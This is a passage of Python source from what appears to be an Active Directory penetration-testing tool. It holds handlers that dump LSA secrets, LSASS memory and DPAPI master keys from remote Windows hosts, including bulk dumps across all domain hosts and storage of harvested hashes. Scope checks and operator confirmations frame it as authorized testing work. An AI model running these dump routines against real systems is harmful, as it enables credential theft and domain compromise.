                # false claim. Keep the hash, keep the reason.
                lines.append(
                    "[machine account] unattributed: "
                    f"{machine_account_reason or 'owner not established'}"
                )
                lines.append(f"    nt_hash: {result.machine_account_nt_hash}")
        for secret in result.secrets:
            name = str(getattr(secret, "name", "") or "")
            attributed = attributions.get(name)
            if attributed is None:
                if name in INTERNAL_LSA_SECRET_NAMES:
                    raw = getattr(secret, "raw", None)
                    if raw and name != MACHINE_ACCOUNT_SECRET_NAME:
                        lines.append(f"[{name}] {raw.hex()}")
                continue
            if attributed.is_credential:
                lines.append(
                    f"[{name}] {attributed.label} -> "
                    f"{attributed.principal} : {attributed.secret}"
                    f" ({attributed.secret_kind})"
                )
                if attributed.aes256:
                    lines.append(f"    aes256: {attributed.aes256}")
                if attributed.aes128:
                    lines.append(f"    aes128: {attributed.aes128}")
            else:
                raw = getattr(secret, "raw", None)
                lines.append(
                    f"[{name}] {attributed.label} -> unattributed: "
                    f"{attributed.evidence_reason}"
                )
                if raw:
                    lines.append(f"    material: {raw.hex()}")
        os.makedirs(os.path.dirname(output_path), exist_ok=True)
        with open(output_path, "w", encoding="utf-8") as fh:
            fh.write("\n".join(lines) + "\n")
        print_info_debug(f"[lsa] evidence written to {output_path}")
    except Exception as exc:  # noqa: BLE001
        telemetry.capture_exception(exc)
        print_exception(exception=exc)
        print_info_debug(f"[lsa] evidence file write failed: {exc}")


def _native_execute_dump_lsa(
    shell: Any,
    *,
    domain: str,
    host: str,
    auth_username: str | None,
    include_machine_accounts: bool,
) -> None:
    """Native LSA dump fast-path using NativeDumpService + DumpDisplay."""
    if not _dump_host_in_scope(shell, host, domain, "LSA"):
        return
    display = DumpDisplay()
    workspace_dir = _native_workspace_dir(shell, domain)
    config = _build_smb_config_from_shell(shell, host, domain)
    svc = NativeDumpService()
    # Monotonic: the scan physically steps the wall clock for DC time sync,
    # so a wall-clock delta across a dump can come back negative or huge.
    started = time.monotonic()

    # Probe the host's endpoint posture BEFORE the dump — see the matching
    # comment in ``_native_execute_dump_sam``. One probe, three consumers.
    fp = _run_native_async(
        probe_endpoint_posture(config, dump_label="LSA", host=host, shell=shell)
    )

    display.operation_header("LSA Dump", host=host, phases=4)
    display.phase_start(1, 4, "Building SMB connection")
    display.phase_start(2, 4, "Saving SECURITY + SYSTEM hives via remote registry")
    display.phase_start(3, 4, "Downloading hive files over SMB")
    display.phase_start(4, 4, "Parsing LSA secrets")

    try:
        result = _run_native_async(svc.dump_lsa(config, workspace_dir=workspace_dir))
    except Exception as exc:
        telemetry.capture_exception(exc)
        print_exception(exception=exc)
        # A dump that RAISED is the case this feature was built for, and it was
        # the one case that left no trace: the live hint is gated on the
        # returned result, the attempt record came after it, so a read the EDR
        # interrupted on every attempt produced neither. Observed live against
        # a CrowdStrike-protected host: the run ended on a bare SMB error with
        # no panel telling the operator it was very likely the product, which
        # is the exact confusion the panel exists to prevent.
        _report_failed_dump_attempt(
            shell,
            technique="DumpLSA",
            dump_label="LSA",
            domain=domain,
            host=host,
            fp=fp,
            exc=exc,
        )
        display.phase_error(f"LSA dump failed: {exc}")
        return

    # Stamp the defensive-posture context onto the DumpLSA attack-step edge,
    # mirroring the DumpLSASS pattern exactly (derive + stamp, best-effort).
    # ``_update_active_attack_graph_step_status`` merges the notes into the
    # step details ONLY when a DumpLSA attack-step is active — a no-op for
    # a run outside an attack path (the REPL `dump_*` commands, or `adscan execute dump_*`).
    try:
        posture_notes = derive_registry_posture_notes(
            success=result.success,
            source_method=result.source_method,
            inline_retry_exhausted=result.inline_retry_exhausted,
            fp=fp,
        )
        updater = getattr(shell, "_update_active_attack_graph_step_status", None)
        if callable(updater):
            updater(
                domain=domain,
                status="success" if result.success else "attempted",
                notes=posture_notes,
            )
    except Exception as exc:  # noqa: BLE001 — posture stamping must never break the dump
        telemetry.capture_exception(exc)
        print_exception(exception=exc)
        print_info_debug(f"[dump_lsa] posture-context stamp skipped: {exc}")
    # Record this attempt for the client's endpoint-defense section. Separate
    # from the edge stamp above, which is a no-op outside an attack path: this
    # covers the workbench and `adscan execute` runs too, which are exactly
    # where an operator tests one host against one product.
    try:
        record_attempt(
            shell,
            technique="DumpLSA",
            domain=domain,
            host=host,
            fp=fp,
            outcome=outcome_for(
                success=result.success,
                interrupted_every_retry=result.inline_retry_exhausted,
            ),
            source_method=result.source_method,
        )
        record_endpoint_defense_for_domain(shell, domain)
    except Exception as exc:  # noqa: BLE001 — a record must never break the dump
        telemetry.capture_exception(exc)
        print_exception(exception=exc)


    # Live operator heads-up: fires immediately at the moment of failure, so
    # the operator does not mistake endpoint interference for an ADscan bug.
    if result.inline_retry_exhausted:
        try:
            render_edr_interference_hint(dump_label="LSA", fp=fp, confirmed=True)
        except Exception as exc:  # noqa: BLE001 — a terminal hint must never break the dump
            telemetry.capture_exception(exc)
            print_exception(exception=exc)

    if not result.success:
        display.phase_error(result.error or "LSA dump failed")
        return

    has_machine_hash = bool(result.machine_account_nt_hash)
    if not result.secrets and not has_machine_hash:
        display.no_credentials_found("LSA")
        return

    # ``$MACHINE.ACC`` is the computer-account password of THIS host, so the
    # name it is filed under has to come from this host. The domain
    # controller's name is a different machine: reaching for it when the
    # target was addressed by IP filed one member server's machine account
    # under the DC's name.
    machine_user, machine_account_reason = _resolve_dumped_machine_account(
        shell,
        domain=domain,
        host=host,
        computer_name=getattr(result, "computer_name", None),
    )
    if has_machine_hash and not machine_user:
        print_info_debug(f"[lsa] machine account unattributed: {machine_account_reason}")

    # Resolve every ``_SC_*`` secret to the account it actually belongs to
    # before anything is shown or stored. The registry key a secret was cached
    # under is a service identifier, never a username.
    attributions = _attribute_lsa_secrets_for_host(
        shell,
        result.secrets,
        domain=domain,
        host=host,
        machine_account=machine_user or "",
    )

    # One pass decides what each recovered item IS, so the table, the counts
    # and the summary can never disagree about it.
    harvest = build_lsa_harvest(
        result.secrets,
        attributions,
        domain=domain,
        host=host,
        machine_account=machine_user,
        machine_account_nt_hash=result.machine_account_nt_hash,
    )
    credentials = [r for r in harvest if r.group is LsaHarvestGroup.CREDENTIAL]
    key_material = [r for r in harvest if r.group is LsaHarvestGroup.KEY_MATERIAL]
    unattributed = [r for r in harvest if r.group is LsaHarvestGroup.UNATTRIBUTED]
    counts: dict[CredentialType, int] = {CredentialType.LSA: len(credentials)}

    # Phase 1: display only (Live active, no console prints allowed).
    # Grouped, because a login and a master key are different things and a flat
    # list invites the operator to read the second as the first.
    display.start_credential_stream("LSA Secrets")
    try:
        if credentials:
            display.stream_section(
                "CREDENTIALS",
                _harvest_hint(
                    len(credentials),
                    "account you can authenticate as",
                    "accounts you can authenticate as",
                ),
            )
            for row in credentials:
                display.stream_credential(
                    CredentialType.LSA, row.account, row.value, extras=row.detail
                )
        if key_material:
            display.stream_section(
                "KEY MATERIAL",
                _harvest_hint(
                    len(key_material),
                    "item that unlocks other secrets, not a login",
                    "items that unlock other secrets, not logins",
                ),
            )
            for row in key_material:
                display.stream_key_material(row.account, row.value, row.detail)
        if unattributed:
            display.stream_section(
                "UNATTRIBUTED",
                _harvest_hint(
                    len(unattributed),
                    "secret recovered, owning account not established",
                    "secrets recovered, owning account not established",
                ),
            )
            for row in unattributed:
                display.stream_unattributed(row.account, row.value, row.detail)
    finally:
        display.stop_credential_stream()

    # Phase 2: persist machine account hash + AES keys.
    if include_machine_accounts and machine_user and result.machine_account_nt_hash:
        try:
            from adscan_internal.cli.machine_account_persist import (
                persist_machine_account_credential,
            )
            persist_machine_account_credential(
                shell,
                domain=domain,
                machine_account=machine_user,
                nt_hash=result.machine_account_nt_hash,
                kerberos_password=result.machine_account_kerberos_password,
                dc_hostname=machine_user.rstrip("$") or None,
                source_steps=_build_dump_source_steps(
                    domain=domain,
                    dump_kind="LSA",
                    host=host,
                    auth_username=auth_username,
                    credential_username=machine_user,
                    secret=result.machine_account_nt_hash,
                ),
                skip_hash_cracking=True,
                verify_credential=False,
                prompt_for_user_privs_after=False,
                ensure_fresh_kerberos_ticket=False,
                ui_silent=True,
                credential_origin="lsa_secrets",
            )
        except Exception as add_exc:
            telemetry.capture_exception(add_exc)
            print_exception(exception=add_exc)

    # Phase 3: persist the attributed secrets under the account each belongs to.
    # These include DefaultPassword (attributed to the real user via Winlogon),
    # service-account passwords resolved through the service's logon account,
    # and gMSA managed passwords recovered from a cached blob. Anything that
    # could not be attributed with certainty is recorded as evidence in phase 4
    # and never stored as a credential.
    _persist_attributed_lsa_secrets(
        shell,
        attributions,
        domain=domain,
        host=host,
        auth_username=auth_username,
    )

    # Phase 4: evidence file — every recovered secret, attributed or not.
    _write_lsa_evidence_file(
        shell,
        result,
        attributions,
        domain=domain,
        host=host,
        machine_account=machine_user,
        machine_account_reason=machine_account_reason,
    )

    display.summary(
        counts,
        len(credentials),
        host,
        elapsed=time.monotonic() - started,
        key_material_count=len(key_material),
        unattributed_count=len(unattributed),
    )


def _native_execute_dump_lsass(
    shell: Any,
    *,
    domain: str,
    host: str,
) -> None:
    """Native LSASS dump fast-path using NativeDumpService + DumpDisplay."""
    if not _dump_host_in_scope(shell, host, domain, "LSASS"):
        return
    display = DumpDisplay()
    workspace_dir = _native_workspace_dir(shell, domain)
    config = _build_smb_config_from_shell(shell, host, domain)
    svc = NativeDumpService()

    display.operation_header("LSASS Dump", host=host, phases=3)
    display.phase_start(1, 3, "Triggering remote LSASS minidump")
    display.phase_start(2, 3, "Streaming dump file over SMB")
    display.phase_start(3, 3, "Parsing credentials with pypykatz")

    try:
        result = _run_native_async(
            svc.dump_lsass(config, workspace_dir=workspace_dir, prefer_backend="auto")
        )
    except Exception as exc:
        telemetry.capture_exception(exc)
        print_exception(exception=exc)
        display.phase_error(f"LSASS dump failed: {exc}")
        return

    if not result.success:
        display.phase_error(result.error or "LSASS dump failed")
        return

    if not result.credentials:
        display.no_credentials_found("LSASS")
        return

    counts: dict[CredentialType, int] = {CredentialType.LSASS: 0}

    # Phase 1: display only (Live active, no console prints allowed).
    display.start_credential_stream(f"LSASS Credentials (backend={result.backend})")
    try:
        for cred in result.credentials:
            account = (
                f"{cred.domain}\\{cred.username}" if cred.domain else cred.username
            )
            secret = cred.nt_hash or cred.lm_hash or cred.sha1 or ""
            display.stream_credential(CredentialType.LSASS, account, secret)
            counts[CredentialType.LSASS] += 1
    finally:
        display.stop_credential_stream()

    display.summary(counts, sum(counts.values()), host, elapsed=0)

    # Phase 2: persist (Live stopped, verification + TGT panels render cleanly).
    _creds = getattr(shell, "current_creds", None) or {}
    auth_username: str | None = str(_creds.get("username") or "").strip() or None
    for cred in result.credentials:
        if cred.username and (cred.nt_hash or cred.lm_hash or cred.sha1):
            secret = cred.nt_hash or cred.lm_hash or cred.sha1 or ""
            try:
                _persist_dumped_credential(
                    shell,
                    domain or cred.domain,
                    cred.username,
                    secret,
                    source_steps=_build_dump_source_steps(
                        domain=domain,
                        dump_kind="LSASS",
                        host=host,
                        auth_username=auth_username,
                        credential_username=cred.username,
                        secret=secret,
                        source_protocol="smb",
                    ),
                    skip_hash_cracking=False,
                    verify_credential=False,
                    prompt_for_user_privs_after=False,
                    ensure_fresh_kerberos_ticket=False,
                    ui_silent=True,
                    credential_origin="lsass_dump",
                )
            except Exception as add_exc:
                telemetry.capture_exception(add_exc)
                print_exception(exception=add_exc)


def _dpapi_backup_key_host_in_scope(
    shell: Any, *, domain: str, pdc_ip: str, pdc_hostname: str | None
) -> bool:
    """Whether the scope lets a DPAPI dump read the domain backup key off the PDC.

    Asked as host work on the controller (the backup-key read is not a
    directory-plane contact). Returns False after one operator line.
    """
    host = str(pdc_hostname or pdc_ip or "").strip()
    if not host:
        return True
    prepare_targets_for_scope(shell, [host], address=lambda _host: pdc_ip, domain=domain)
    return require_host_in_scope(
        shell,
        host=host,
        connect_address=pdc_ip or None,
        surface=_DUMP_SCOPE_SURFACE,
        what="DPAPI domain backup key read",
        domain=domain,
    )


def _native_execute_dump_dpapi(
    shell: Any,
    *,
    domain: str,
    host: str,
    auth_username: str | None,
) -> None:
    """Native DPAPI dump: auto-detecting DA and non-DA routes."""
    import tempfile
    from adscan_internal.services.exploitation.dump_display import DumpDisplay

    if not _dump_host_in_scope(shell, host, domain, "DPAPI"):
        return
    display = DumpDisplay()
    domains_data = getattr(shell, "domains_data", None) or {}
    pdc_ip = str(domains_data.get(domain, {}).get("pdc") or "").strip()
    pdc_hostname: str | None = (domains_data.get(domain) or {}).get("pdc_hostname")

    if not pdc_ip:
        print_error("DPAPI dump requires a known PDC. Run enumeration first.")
        return

    # --- Phase 1: DA detection from workspace ---
    known_da: bool | None = None
    get_admins = getattr(shell, "get_domain_admins", None)
    if callable(get_admins):
        try:
            da_list = get_admins(domain) or []
            creds = getattr(shell, "current_creds", None) or {}
            current_user = (creds.get("username") or "").lower()
            if current_user and da_list:
                known_da = current_user in [u.lower() for u in da_list]
        except Exception as exc:  # noqa: BLE001
            telemetry.capture_exception(exc)
            print_exception(exception=exc)

    # The domain backup key is read off the PDC (MS-BKRP over LSARPC): host
    # work on the controller, a second host beside the one being dumped. When
    # the scope keeps the PDC from host work (a deny entry, an allow-list that
    # does not name it, directory-only access to controllers), the dump takes
    # the non-DA route and the key is never requested.
    if known_da is not False and not _dpapi_backup_key_host_in_scope(
        shell, domain=domain, pdc_ip=pdc_ip, pdc_hostname=pdc_hostname
    ):
        known_da = False

    # Determine mode label for header (may be updated after live probe)
    mode_label = (
        "da" if known_da is True else ("non-da" if known_da is False else "unknown")
    )
    display.dpapi_operation_header(
        domain=mark_sensitive(domain, "domain"),
        target_host=mark_sensitive(host, "host"),
        mode=mode_label,
    )

    # Show mode line up front
    if known_da is None:
        display.dpapi_phase_done(1, 4, True, "Probing DC for DA status...")
    elif known_da:
        display.dpapi_phase_done(1, 4, True, "DA confirmed (workspace)")
    else:
        display.dpapi_phase_done(
            1,
            4,
            False,
            "Non-DA: switching to password + DPAPI_SYSTEM route",
        )

    config = _build_smb_config_from_shell(shell, host, domain)
    # ``_build_smb_config_from_shell`` already resolves the SPN FQDN into
    # ``target_hostname`` (from the workspace inventory) and anchors ``kdc_ip``
    # to the domain DC. Do NOT overwrite ``target_hostname`` with the raw IP —
    # that reintroduces the ``cifs/<ip>`` Kerberos failure this builder fixes.
    config.target_ip = host
    if pdc_ip:
        config.kdc_ip = pdc_ip

    # Probe the host's endpoint posture BEFORE the dump, the same as the other
    # credential-dump paths. DPAPI had no fingerprinting step at all, so its
    # interference hint could only ever say "no product was checked".
    fp = _run_native_async(
        probe_endpoint_posture(config, dump_label="DPAPI", host=host, shell=shell)
    )

    display.dpapi_phase_done(2, 4, True, "Acquiring keys...")

    svc = DpapiNativeDumpService()
    with tempfile.TemporaryDirectory(prefix="adscan-dpapi-") as tmp:
        result: DpapiFullDumpResult = _run_native_async(
            svc.dump(
                config,
                target_host=host,
                domain=domain,
                workspace_dir=Path(tmp),
                known_da=known_da,
                pdc_ip=pdc_ip,
                pdc_hostname=pdc_hostname,
                endpoint_fingerprint=fp,
            )
        )

    # Record this attempt for the client's endpoint-defense section. DPAPI has
    # no per-retry interruption signal (it builds its own RemoteRegistry with
    # no retry infrastructure, see BACKLOG), so the outcome is honestly
    # completed-or-undetermined and is never attributed to a product.
    # Stamp the defensive-posture context onto the DumpDPAPI attack-step edge,
    # mirroring the DumpLSA/DumpSAM pattern exactly (derive + stamp,
    # best-effort). Without this the platform's edge panel carried no posture
    # sentence for a DPAPI edge while every sibling technique had one, which a
    # real engagement surfaced: the fingerprint and the outcome were already
    # here for the attempt ledger, only the authored sentence was missing.
    try:
        dpapi_posture_notes = derive_dpapi_posture_notes(
            success=result.success, fp=fp
        )
        updater = getattr(shell, "_update_active_attack_graph_step_status", None)
        if callable(updater):
            updater(
                domain=domain,
                status="success" if result.success else "attempted",
                notes=dpapi_posture_notes,
            )
    except Exception as exc:  # noqa: BLE001 — posture stamping must never break the dump
        telemetry.capture_exception(exc)
        print_exception(exception=exc)
        print_info_debug(f"[dump_dpapi] posture-context stamp skipped: {exc}")
    try:
        record_attempt(
            shell,
            technique="DumpDPAPI",
            domain=domain,
            host=host,
            fp=fp,
            outcome=outcome_for(success=result.success),
        )
        record_endpoint_defense_for_domain(shell, domain)
    except Exception as exc:  # noqa: BLE001 — a record must never break the dump
        telemetry.capture_exception(exc)
        print_exception(exception=exc)

    total_mk = len(result.decrypted_masterkeys) + len(result.locked_masterkeys)
    dec_mk = len(result.decrypted_masterkeys)

    if result.mode == "non-da":
        text = (
            f"{dec_mk} masterkeys decrypted (password + DPAPI_SYSTEM)"
            if dec_mk
            else "0 masterkeys decrypted (no matching keys)"
        )
        display.dpapi_phase_done(3, 4, dec_mk > 0, text)
    else:
        text = (
            f"{dec_mk} masterkeys decrypted via backup key"
            if dec_mk
            else "0 masterkeys decrypted"
        )
        display.dpapi_phase_done(3, 4, dec_mk > 0, text)

    n_creds = len(result.credentials)
    display.dpapi_phase_done(
        4, 4, True, "Looting Credential Manager + Vault + Browsers"
    )

    # --- Classify + verify candidates against the domain ---
    from adscan_internal.services.exploitation.dpapi_credential_processor import (
        process_dpapi_credentials,
    )

    # How many recovered secrets are tried per account is the sign-in lockout
    # guard's decision (scan policy margin + live badPwdCount), not this caller's.
    ad_users = _load_dpapi_ad_users(shell, domain)
    enriched = _run_native_async(
        process_dpapi_credentials(
            result.credentials,
            domain=domain,
            pdc_ip=pdc_ip,
            domains_data=domains_data,
            ad_users=ad_users,
        )
    )

    # Display: full provenance table if we have credentials, summary otherwise.
    if enriched:
        display.dpapi_provenance_table(enriched)
    else:
        display.no_credentials_found("DPAPI")

    pvk_preview = result.backup_key_pvk[:4].hex() if result.backup_key_pvk else None
    display.dpapi_footer(
        decrypted=dec_mk,
        total_masterkeys=total_mk,
        cred_count=n_creds,
        mode=result.mode,
        elapsed=result.elapsed_seconds,
        backup_key_preview=pvk_preview,
    )

    if result.errors:
        for err in result.errors:
            print_warning(f"DPAPI: {err}")

    # --- Workspace persistence ---
    _persist_dpapi_result(shell, result, enriched=enriched, domain=domain, host=host)


def execute_dump_lsa(
    shell: Any,
    command: str,
    domain: str,
    host: str,
    auth_username: str | None = None,
    include_machine_accounts: bool = True,
) -> None:
    """Execute an LSA dump through the native async SMB stack only."""
    _ = command
    try:
        if not _native_dump_supported(shell, host):
            print_error(
                "Native LSA dump cannot start because no usable native SMB credential "
                "context is available. external-command fallback has been removed."
            )
            return
        _native_execute_dump_lsa(
            shell,
            domain=domain,
            host=host,
            auth_username=auth_username,
            include_machine_accounts=include_machine_accounts,
        )
    except Exception as e:
        telemetry.capture_exception(e)
        print_error("Error during native LSA dump.")
        print_exception(show_locals=False, exception=e)


def execute_dump_sam(
    shell: Any,
    command: str,
    domain: str,
    host: str,
    auth_username: str | None = None,
) -> None:
    """Execute a SAM dump through the native async SMB stack only."""
    _ = command
    try:
        if not _native_dump_supported(shell, host):
            print_error(
                "Native SAM dump cannot start because no usable native SMB credential "
                "context is available. external-command fallback has been removed."
            )
            return
        _native_execute_dump_sam(
            shell,
            domain=domain,
            host=host,
            auth_username=auth_username,
        )
    except Exception as e:
        telemetry.capture_exception(e)
        print_error("Error during native SAM dump.")
        print_exception(show_locals=False, exception=e)


def execute_dump_dpapi(
    shell: Any,
    command: str,
    domain: str,
    host: str,
    auth_username: str | None = None,
) -> None:
    """Execute a DPAPI dump through the native async SMB stack only."""
    _ = (command, auth_username)
    try:
        if not _native_dump_supported(shell, host):
            print_error(
                "Native DPAPI dump cannot start because no usable native SMB credential "
                "context is available. external-command fallback has been removed."
            )
            return
        _native_execute_dump_dpapi(
            shell,
            domain=domain,
            host=host,
            auth_username=auth_username,
        )
    except Exception as e:
        telemetry.capture_exception(e)
        print_error("Error during native DPAPI dump.")
        print_exception(show_locals=False, exception=e)


def execute_dump_lsass(shell: Any, command: str, domain: str, host: str) -> None:
    """Execute an LSASS dump through the native async SMB stack only."""
    _ = command
    try:
        if not _native_dump_supported(shell, host):
            print_error(
                "Native LSASS dump cannot start because no usable native SMB credential "
                "context is available. Legacy LSASS fallback has been removed."
            )
            return
        _native_execute_dump_lsass(
            shell,
            domain=domain,
            host=host,
        )
    except Exception as e:
        telemetry.capture_exception(e)
        print_error("Error during native LSASS dump.")
        print_exception(show_locals=False, exception=e)


def execute_dump_rest(shell: Any, command: str, domain: str, host: str) -> None:
    """Reject generic subprocess dump execution after native migration."""
    _ = (shell, command, domain, host)
    print_error(
        "Generic subprocess dump execution has been removed. "
        "Use the native SAM, LSA, DPAPI, or LSASS dump paths."
    )


# ============================================================================
# CLI Command Handlers (ask_for_* and do_* functions)
# ============================================================================


def run_ask_for_dump_host(
    shell: Any,
    *,
    domain: str,
    host: str,
    username: str,
    password: str,
    islocal: str,
) -> None:
    """Prompt user to dump credentials from remote host(s)."""
    pdc = shell.domains_data.get(domain, {}).get("pdc", "N/A")
    cred_type = "Local Admin" if islocal else "Domain Admin"
    host_display = (
        host
        if isinstance(host, str)
        else f"{len(host)} hosts"
        if isinstance(host, list)
        else "target host(s)"
    )

    if _prompt_events.ask_as("dumps.run_ask_for_dump_host", confirm_operation)(
        operation_name="Remote Credential Extraction",
        description="Extracts credentials from SAM, LSA Secrets, DPAPI, and LSASS memory dumps",
        context={
            "Domain": domain,
            "PDC": pdc,
            "Target Host(s)": host_display,
            "Username": username,
            "Credential Type": cred_type,
            "Sources": "SAM, LSA, DPAPI, LSASS",
        },
        default=True,
        icon="💾",
        show_panel=True,
    ):
        run_dump_host(
            shell,
            domain=domain,
            host=host,
            username=username,
            password=password,
            islocal=islocal,
        )


def run_dump_host(
    shell: Any,
    *,
    domain: str,
    host: str,
    username: str,
    password: str,
    islocal: str,
) -> None:
    """Professional credential dumping with progress tracking."""
    cred_type = "Hash" if shell.is_hash(password) else "Password"
    auth_scope = "Local" if islocal.lower() == "true" else "Domain"

    # --- Premium session header ---
    try:
        _dh_domain = str(domain or "")
        _domains_data = getattr(shell, "domains_data", {}) or {}
        _domain_info = (
            _domains_data.get(_dh_domain, {}) if isinstance(_domains_data, dict) else {}
        ) or {}
        _dh_dc = str(_domain_info.get("pdc", "") or "")
        _dh_user = str(username or "")
        _dh_cred = (
            f"{_dh_user} / {_dh_domain.upper()}"
            if _dh_user and _dh_domain
            else _dh_user
        )
        print_session_header(
            SessionHeader(
                workspace=str(getattr(shell, "current_workspace", "") or ""),
                target_domain=_dh_domain,
                dc_ip=_dh_dc,
                credential_label=_dh_cred,
                scan_mode="dumps",
            )
        )
    except Exception:  # noqa: BLE001 - cosmetic header must never block dump
        pass

    # Initialize progress tracker for credential dumping
    tracker = ScanProgressTracker(
        "Host Credential Extraction",
        total_steps=4,
    )

    # Start workflow with detailed information
    tracker.start(
        details={
            "Domain": domain,
            "Target Host": host,
            "Username": username,
            "Credential Type": cred_type,
            "Authentication Scope": auth_scope,
        }
    )

    # Step 1: SAM Database Dump
    tracker.start_step("SAM Database Dump", details="Extracting local account hashes")
    try:
        run_dump_sam(
            shell,
            domain=domain,
            username=username,
            password=password,
            host=host,
            islocal=islocal,
        )
        tracker.complete_step(details="SAM extraction completed")
    except Exception as e:
        telemetry.capture_exception(e)
        print_exception(exception=e)
        tracker.fail_step(details=f"SAM dump error: {str(e)[:50]}")

    # Step 2: LSA Secrets Dump
    tracker.start_step("LSA Secrets Dump", details="Extracting cached credentials")
    try:
        run_dump_lsa(
            shell,
            domain=domain,
            username=username,
            password=password,
            host=host,
            islocal=islocal,
        )
        tracker.complete_step(details="LSA extraction completed")
    except Exception as e:
        telemetry.capture_exception(e)
        print_exception(exception=e)
        tracker.fail_step(details=f"LSA dump error: {str(e)[:50]}")

    # Step 3: DPAPI Credentials
    tracker.start_step("DPAPI Credential Dump", details="Extracting DPAPI master keys")
    try:
        run_dump_dpapi(
            shell,
            domain=domain,
            username=username,
            password=password,
            host=host,
            islocal=islocal,
        )
        tracker.complete_step(details="DPAPI extraction completed")
    except Exception as e:
        telemetry.capture_exception(e)
        print_exception(exception=e)
        tracker.fail_step(details=f"DPAPI dump error: {str(e)[:50]}")

    # Step 4: LSASS Process Dump
    tracker.start_step(
        "LSASS Memory Dump", details="Extracting credentials from memory"
    )
    try:
        if _is_bulk_dump_target(host):
            tracker.complete_step(
                details="LSASS skipped (multi-host target not supported)"
            )
        else:
            run_ask_for_dump_lsass(
                shell,
                domain=domain,
                username=username,
                password=password,
                host=host,
                islocal=islocal,
            )
            tracker.complete_step(details="LSASS dump completed")
    except Exception as e:
        telemetry.capture_exception(e)
        print_exception(exception=e)
        tracker.fail_step(details=f"LSASS dump error: {str(e)[:50]}")

    # Print workflow summary
    tracker.print_summary()

    # --- End-of-run loot card ---
    try:
        _loot_domain = str(domain or getattr(shell, "current_domain", "") or "")
        _domains_data = getattr(shell, "domains_data", {}) or {}
        _domain_info = (
            _domains_data.get(_loot_domain, {})
            if isinstance(_domains_data, dict)
            else {}
        ) or {}
        _owned = list(_domain_info.get("owned_accounts", []) or [])
        print_session_loot_card(
            SessionLootCard(
                domain=_loot_domain,
                owned_accounts=_owned,
            )
        )
    except Exception:  # noqa: BLE001 - loot card is cosmetic, never block exit
        pass


def run_do_dump_host(shell: Any, args: str) -> None:
    """
    Dumps the credentials of a host.

    Args:
        shell: The active `PentestShell` instance (from `adscan.py`).
        args: A string containing space-separated arguments:
            - domain (str): The domain name.
            - host (str): The target host.
            - username (str): The username for authentication.
            - password (str): The password for the specified username.
            - islocal (str): Indicates if the operation is local ('true') or remote ('false').

    The function dumps the LSA, DPAPI and asks for LSASS credentials of the target host.
    """
    args_list = args.split()
    if len(args_list) != 5:
        print_instruction(
            "Usage: dump_host <domain> <host> <username> <password> <islocal>"
        )
        return

    domain = args_list[0]
    host = args_list[1]
    username = args_list[2]
    password = args_list[3]
    islocal = args_list[4]

    run_dump_host(
        shell,
        domain=domain,
        host=host,
        username=username,
        password=password,
        islocal=islocal,
    )


def run_ask_for_dump_registries(
    shell: Any,
    *,
    domain: str,
    username: str,
    password: str,
) -> None:
    """Prompt user to dump registry hives from Domain Controller."""
    pdc = shell.domains_data.get(domain, {}).get("pdc", "N/A")

    if _prompt_events.ask_as("dumps.run_ask_for_dump_registries", confirm_operation)(
        operation_name="Remote Registry Dump",
        description="Extracts Windows Registry hives from the Primary Domain Controller",
        context={
            "Domain": domain,
            "PDC": pdc,
            "Username": username,
            "Target Hives": "SAM, SECURITY, SYSTEM",
            "Output Location": f"\\\\{shell.myip}\\smbFolder"
            if shell.myip
            else "SMB Share",
        },
        default=True,
        icon="📋",
    ):
        run_dump_registries(
            shell,
            domain=domain,
            username=username,
            password=password,
        )


def run_do_dump_registries(shell: Any, args: str) -> None:
    """
    Dumps the registries of a domain.

    Args:
        shell: The active `PentestShell` instance (from `adscan.py`).
        args: A string containing space-separated arguments:
            - domain (str): The domain name.
            - username (str): The username for authentication.
            - password (str): The password for the specified username.

    The function dumps the registries of the target PDC using the specified
    username and password for authentication.
    """
    args_list = args.split()
    if len(args_list) != 3:
        print_error("Usage: dump_registries <domain> <username> <password>")
        return
    domain = args_list[0]
    username = args_list[1]
    password = args_list[2]
    run_dump_registries(
        shell,
        domain=domain,
        username=username,
        password=password,
    )


def run_ask_for_dump_all_lsa(
    shell: Any,
    *,
    domain: str,
    username: str,
    password: str,
) -> None:
    """Prompt user to dump LSA credentials from all hosts in domain.

    Renders the OPSEC disclosure panel first so the operator sees the
    telemetry footprint before the confirmation prompt.
    """
    marked_domain = mark_sensitive(domain, "domain")
    _render_opsec_panel(
        "lsa",
        target_label=f"All hosts in [bold]{marked_domain}[/bold]",
    )
    if _prompt_events.ask_as("dumps.run_ask_for_dump_all_lsa", Confirm.ask)(
        f"  [{_AMBER}]Proceed with LSA bulk dump across {marked_domain}?[/{_AMBER}]",
        default=False,
    ):
        run_dump_lsa(
            shell,
            domain=domain,
            username=username,
            password=password,
            host="All",
            islocal="false",
        )
    else:
        _CONSOLE.print(
            f"  [{_MUTED}]LSA bulk dump aborted at the OPSEC gate.[/{_MUTED}]"
        )


def run_ask_for_dump_all_sam(
    shell: Any,
    *,
    domain: str,
    username: str,
    password: str,
) -> None:
    """Prompt user to dump SAM credentials from all hosts in domain.

    Renders the OPSEC disclosure panel first so the operator sees the
    telemetry footprint before the confirmation prompt.
    """
    marked_domain = mark_sensitive(domain, "domain")
    _render_opsec_panel(
        "sam",
        target_label=f"All hosts in [bold]{marked_domain}[/bold]",
    )
    if _prompt_events.ask_as("dumps.run_ask_for_dump_all_sam", Confirm.ask)(
        f"  [{_AMBER}]Proceed with SAM bulk dump across {marked_domain}?[/{_AMBER}]",
        default=False,
    ):
        run_dump_sam(
            shell,
            domain=domain,
            username=username,
            password=password,
            host="All",
            islocal="false",
        )
    else:
        _CONSOLE.print(
            f"  [{_MUTED}]SAM bulk dump aborted at the OPSEC gate.[/{_MUTED}]"
        )


def run_ask_for_dump_all_dpapi(
    shell: Any,
    *,
    domain: str,
    username: str,
    password: str,
) -> None:
    """Prompt user to dump DPAPI credentials from all hosts in domain.

    Renders the OPSEC disclosure panel first so the operator sees the
    telemetry footprint before the confirmation prompt.
    """
    marked_domain = mark_sensitive(domain, "domain")
    _render_opsec_panel(
        "dpapi",
        target_label=f"All hosts in [bold]{marked_domain}[/bold]",
    )
    if _prompt_events.ask_as("dumps.run_ask_for_dump_all_dpapi", Confirm.ask)(
        f"  [{_AMBER}]Proceed with DPAPI bulk dump across {marked_domain}?[/{_AMBER}]",
        default=False,
    ):
        run_dump_dpapi(
            shell,
            domain=domain,
            username=username,
            password=password,
            host="All",
            islocal="false",
        )
    else:
        _CONSOLE.print(
            f"  [{_MUTED}]DPAPI bulk dump aborted at the OPSEC gate.[/{_MUTED}]"
        )


def run_ask_for_post_da_host_dumps(
    shell: Any,
    *,
    domain: str,
    username: str,
    password: str,
) -> None:
